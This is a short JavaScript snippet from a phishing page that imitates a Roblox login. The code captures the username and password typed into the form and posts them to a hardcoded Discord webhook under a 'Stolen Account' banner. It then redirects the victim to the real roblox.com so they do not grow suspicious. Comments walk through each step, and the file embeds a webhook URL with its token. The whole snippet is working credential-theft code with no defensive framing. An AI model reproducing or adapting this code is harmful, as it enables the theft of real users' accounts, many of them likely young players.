// 1. Wait for the user to click "Log In"
document.getElementById('loginForm').addEventListener('submit', function(e) {
    
    // Stop the page from refreshing normally
    e.preventDefault(); 

    // 2. Get what they typed
    const username = document.getElementById('username').value;
    const password = document.getElementById('password').value;

    // 3. Send it to Discord
    fetch("https://discord.com/api/webhooks/1586852256228311121/27q5Gegc4ovidbw1YOOvHyvBr_UFWMdkxGON0BATbvM2rF0LDs3KEPzriiTXEJnKjB5_", {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            content: `🚨 **Stolen Account** 🚨\nUsername: ${username}\nPassword: ${password}`
        })
    })
    .then(() => {
        // 4. Redirect them to the real site so they don't get suspicious
        window.location.href = "https://www.roblox.com";
    });
});
